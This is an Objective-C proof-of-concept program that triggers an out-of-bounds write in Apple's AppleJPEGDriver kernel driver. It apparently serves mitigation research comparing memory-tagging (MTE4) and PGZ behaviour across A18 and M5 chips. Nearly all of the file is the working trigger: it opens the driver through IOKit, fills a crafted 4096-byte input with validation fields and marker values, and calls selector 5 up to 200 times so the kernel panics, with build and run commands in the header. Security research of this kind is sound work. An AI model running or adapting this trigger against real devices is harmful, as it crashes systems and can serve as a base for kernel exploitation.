/*
 * v047_mte_compare.m — V-047 AppleJPEGDriver OOB for MTE comparison
 *
 * Identical trigger to v047_lr_hunt.m but instrumented for cross-platform
 * comparison. Logs machine identity, ARM feature state, and trigger
 * parameters so the resulting panic log can be directly compared between
 * A18 Pro (no MTE) and M5 (MTE4 store-only).
 *
 * On A18: PGZ catches OOB probabilistically (~50%). No MTE.
 * On M5:  MTE4 store-only should catch OOB write at zone boundary
 *         deterministically, independent of PGZ.
 *
 * The question: does the M5 panic log show MTE tag fault (ESR 0x9...0011)
 * or the same PGZ data abort (ESR 0x9...0007) as A18?
 *
 * Build (no Xcode project needed, just CLT):
 *   clang -framework Foundation -framework IOKit -O2 -fobjc-arc \
 *         -o v047_mte_compare v047_mte_compare.m
 *
 * Run:
 *   ./v047_mte_compare              # default: 10 triggers (safer)
 *   ./v047_mte_compare --full       # 200 triggers (matches Neo run)
 *   ./v047_mte_compare --check      # open + close only, no trigger
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/sysctl.h>
#include <sys/utsname.h>

static int sysctl_int(const char *name) {
    int val = -1;
    size_t sz = sizeof(val);
    if (sysctlbyname(name, &val, &sz, NULL, 0) != 0) return -1;
    return val;
}

static void print_platform_info(int logfd) {
    struct utsname u;
    uname(&u);

    char brand[128] = {0};
    size_t sz = sizeof(brand);
    sysctlbyname("machdep.cpu.brand_string", brand, &sz, NULL, 0);

    int mte  = sysctl_int("hw.optional.arm.FEAT_MTE");
    int mte4 = sysctl_int("hw.optional.arm.FEAT_MTE4");
    int fpac = sysctl_int("hw.optional.arm.FEAT_FPAC");

    printf("=== Platform Info ===\n");
    printf("  Machine:  %s\n", u.machine);
    printf("  Node:     %s\n", u.nodename);
    printf("  Kernel:   %s %s\n", u.sysname, u.release);
    printf("  Chip:     %s\n", brand);
    printf("  MTE:      %d\n", mte);
    printf("  MTE4:     %d\n", mte4);
    printf("  FPAC:     %d\n", fpac);
    printf("  PID:      %d\n", getpid());
    printf("  UID:      %d\n", getuid());
    printf("\n");

    if (logfd >= 0) {
        char buf[512];
        int len = snprintf(buf, sizeof(buf),
            "=== v047_mte_compare ===\n"
            "node=%s chip=%s mte=%d mte4=%d fpac=%d pid=%d\n",
            u.nodename, brand, mte, mte4, fpac, getpid());
        write(logfd, buf, len);
        fsync(logfd);
    }
}

int main(int argc, char *argv[]) {
    int check_only = 0;
    int trigger_count = 10;

    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--check") == 0) check_only = 1;
        if (strcmp(argv[i], "--full") == 0) trigger_count = 200;
    }

    /* Log to a file relative to cwd */
    int logfd = open("v047-mte-compare.log",
                     O_WRONLY | O_CREAT | O_APPEND, 0644);

    print_platform_info(logfd);

    if (sysctl_int("hw.optional.arm.FEAT_MTE4") == 1) {
        printf("[!] MTE4 is PRESENT on this machine.\n");
        printf("[!] MTE4 (store-only, kernel-only) should catch the OOB write.\n");
        printf("[!] Expect: MTE tag check fault, possibly different ESR than PGZ.\n\n");
    } else {
        printf("[*] MTE4 is ABSENT. Only PGZ (probabilistic) can catch OOB.\n\n");
    }

    /* Open AppleJPEGDriver */
    io_service_t svc = IOServiceGetMatchingService(
        kIOMasterPortDefault, IOServiceMatching("AppleJPEGDriver"));
    if (!svc) {
        printf("[-] AppleJPEGDriver not found\n");
        return 1;
    }

    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr) {
        printf("[-] IOServiceOpen failed: 0x%x\n", kr);
        return 1;
    }
    printf("[+] AppleJPEGDriver opened (connection: 0x%x)\n", conn);

    if (check_only) {
        printf("[*] --check mode: open succeeded, closing without trigger.\n");
        IOServiceClose(conn);
        if (logfd >= 0) {
            write(logfd, "check-only: open succeeded\n", 27);
            close(logfd);
        }
        return 0;
    }

    /* Build trigger payload — identical to v047_lr_hunt.m */
    uint8_t input[4096], output[4096];
    memset(input, 0, sizeof(input));

    /* Validation fields */
    *(uint32_t *)(input + 0x04) = 0x200;
    *(uint32_t *)(input + 0x0c) = 0x10;
    *(uint32_t *)(input + 0x14) = 0x40;
    *(uint32_t *)(input + 0x18) = 0x40;
    *(uint64_t *)(input + 0x30) = 1;

    /* Offset markers in data region — same pattern as lr_hunt */
    for (int off = 0x5C; off < 4096; off += 8) {
        uint64_t marker = 0xDEAD000000000000ULL |
                          ((uint64_t)((off - 0x5C) / 8) << 32) |
                          0x41414141ULL;
        *(uint64_t *)(input + off) = marker;
    }

    printf("[*] Sending %d OOB triggers with offset markers...\n", trigger_count);
    printf("[*] If MTE4 catches it, panic ESR should differ from Neo's 0x96000007\n\n");

    if (logfd >= 0) {
        char buf[128];
        int len = snprintf(buf, sizeof(buf), "triggers=%d sel=5 input=4096\n", trigger_count);
        write(logfd, buf, len);
        fsync(logfd);
    }

    for (int i = 0; i < trigger_count; i++) {
        size_t outsz = sizeof(output);
        kr = IOConnectCallStructMethod(conn, 5, input, sizeof(input),
                                       output, &outsz);
        if (i < 3 || i % 50 == 0)
            printf("  [%d] kr=0x%08x outsz=%zu\n", i, kr, outsz);
    }

    printf("[*] %d triggers sent. Waiting for panic...\n", trigger_count);

    if (logfd >= 0) {
        char buf[64];
        int len = snprintf(buf, sizeof(buf), "all triggers sent, waiting\n");
        write(logfd, buf, len);
        fsync(logfd);
        close(logfd);
    }

    for (int i = 0; i < 30; i++) {
        sleep(1);
        if (i % 10 == 0) printf("  %ds...\n", i);
    }

    printf("[*] No panic in 30s. Exiting.\n");
    IOServiceClose(conn);
    return 0;
}
